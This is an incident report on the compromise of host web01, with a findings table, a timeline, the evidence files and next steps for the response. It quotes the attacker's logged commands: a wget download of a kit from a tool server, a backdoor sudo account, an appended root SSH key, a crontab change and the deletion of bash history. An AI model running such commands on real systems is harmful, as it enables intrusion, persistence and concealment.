# Incident report

All times are UTC.

## Summary

- Attacker activity: 2026-11-10 01:40:00 to 2026-11-10 02:45:00 (1 h 5 min)
- Attacker addresses: `203.0.113.66`
- Hosts: `web01`
- Tool servers: `198.51.100.40`
- Account `deploy`: compromised at 2026-11-10 02:01:55
- Account `svc-sync`: created by the attacker at 2026-11-10 02:05:01
- 64 of 116 events are linked to the attacker

## Findings

| Time | Severity | Finding | Technique | Detail | Evidence |
|---|---|---|---|---|---|
| 2026-11-10 01:40:00 | low | Web scan | T1595.002 | `25 requests from 203.0.113.66 (many missing pages)` | access.log:15 |
| 2026-11-10 01:45:30 | high | Possible web shell | T1505.003 | `203.0.113.66 ran /uploads/avatar.php (3 requests)` | access.log:43 |
| 2026-11-10 02:00:00 | medium | SSH brute force | T1110.001 | `22 failures from 203.0.113.66 for 5 account(s)` | auth.log:8 |
| 2026-11-10 02:01:55 | critical | Login after brute force | T1078 | `deploy logged in over SSH (password) from 203.0.113.66` | auth.log:30 |
| 2026-11-10 02:03:20 | high | Tool downloaded | T1105 | `deploy ran as root: /usr/bin/wget http://198.51.100.40/kit.tgz -O /tmp/kit.tgz` | auth.log:31 |
| 2026-11-10 02:05:01 | high | Account created | T1136.001 | `account svc-sync created by deploy on web01` | auth.log:33 |
| 2026-11-10 02:06:30 | high | SSH key added | T1098.004 | `deploy ran as root: /usr/bin/tee -a /root/.ssh/authorized_keys` | auth.log:36 |
| 2026-11-10 02:07:40 | high | Cron job changed | T1053.003 | `deploy ran as root: /usr/bin/crontab /tmp/job` | auth.log:37 |
| 2026-11-10 02:31:40 | high | Large upload | T1048 | `10.0.5.20 sent 262 MB to 198.51.100.40` | conn.log:4 |
| 2026-11-10 02:45:00 | high | History or logs removed | T1070.003 | `svc-sync ran as root: /usr/bin/rm -f /home/deploy/.bash_history` | auth.log:40 |

## Needs a decision

- `deploy also logged in from 10.0.1.44 after the compromise (auth.log:41)`

## Timeline

| Time | Event | Evidence |
|---|---|---|
| 2026-11-10 01:40:00 | `25 web requests from 203.0.113.66 with status 404, until 01:40:48` | access.log:15 and later |
| 2026-11-10 01:45:00 | `203.0.113.66 POST /profile/avatar -> 302` | access.log:42 |
| 2026-11-10 01:45:30 | `3 web requests from 203.0.113.66 with status 200, until 01:46:10` | access.log:43 and later |
| 2026-11-10 02:00:00 | `22 failed SSH logins from 203.0.113.66, until 02:01:45` | auth.log:8 and later |
| 2026-11-10 02:01:55 | `deploy logged in over SSH (password) from 203.0.113.66` | auth.log:30 |
| 2026-11-10 02:03:20 | `deploy ran as root: /usr/bin/wget http://198.51.100.40/kit.tgz -O /tmp/kit.tgz` | auth.log:31 |
| 2026-11-10 02:05:00 | `deploy ran as root: /usr/sbin/useradd -m -s /bin/bash svc-sync` | auth.log:32 |
| 2026-11-10 02:05:01 | `account svc-sync created` | auth.log:33 |
| 2026-11-10 02:05:20 | `deploy ran as root: /usr/sbin/usermod -aG sudo svc-sync` | auth.log:34 |
| 2026-11-10 02:05:21 | `svc-sync added to group sudo` | auth.log:35 |
| 2026-11-10 02:06:30 | `deploy ran as root: /usr/bin/tee -a /root/.ssh/authorized_keys` | auth.log:36 |
| 2026-11-10 02:07:40 | `deploy ran as root: /usr/bin/crontab /tmp/job` | auth.log:37 |
| 2026-11-10 02:11:40 | `svc-sync logged in over SSH (password) from 203.0.113.66` | auth.log:38 |
| 2026-11-10 02:30:00 | `svc-sync ran as root: /usr/bin/tar czf /tmp/db.tgz /var/lib/app` | auth.log:39 |
| 2026-11-10 02:31:40 | `10.0.5.20 connected to 198.51.100.40:443, sent 190,000,000 bytes` | conn.log:4 |
| 2026-11-10 02:38:20 | `10.0.5.20 connected to 198.51.100.40:443, sent 85,000,000 bytes` | conn.log:5 |
| 2026-11-10 02:45:00 | `svc-sync ran as root: /usr/bin/rm -f /home/deploy/.bash_history` | auth.log:40 |

## Next steps

1. Isolate web01 and take a disk and memory image first.
2. Block the attacker and tool server addresses and search other systems for them.
3. Disable deploy, then change passwords and keys everywhere they work.
4. Remove the accounts the attacker made: svc-sync.
5. Check every authorized_keys file on the host against known keys.
6. Review crontabs and /etc/cron* for jobs that were added.
7. Preserve and remove the uploaded script, and fix the upload that allowed it.
8. Find out what data left, and involve legal or privacy staff if it was personal.
9. Rebuild the host from a trusted image. Cleaning a rooted host is not reliable.

## Evidence

| File | Type | Lines | Unreadable | SHA-256 |
|---|---|---|---|---|
| auth.log | auth.log | 41 | 0 | `e8aa957a39bf29887cfd561ee674ddb47797364cfeb25a44e3f9a5e268247b63` |
| access.log | access log | 70 | 0 | `8b75b6d265183a151b35086fd0b6b89eeeec77e3c259c6bf86ec442fb00075ce` |
| conn.log | Zeek conn | 5 | 0 | `66dab3df3e8486c84852b9f389f778bcf139a65cb6125cb5cf23acbf1d821b7c` |
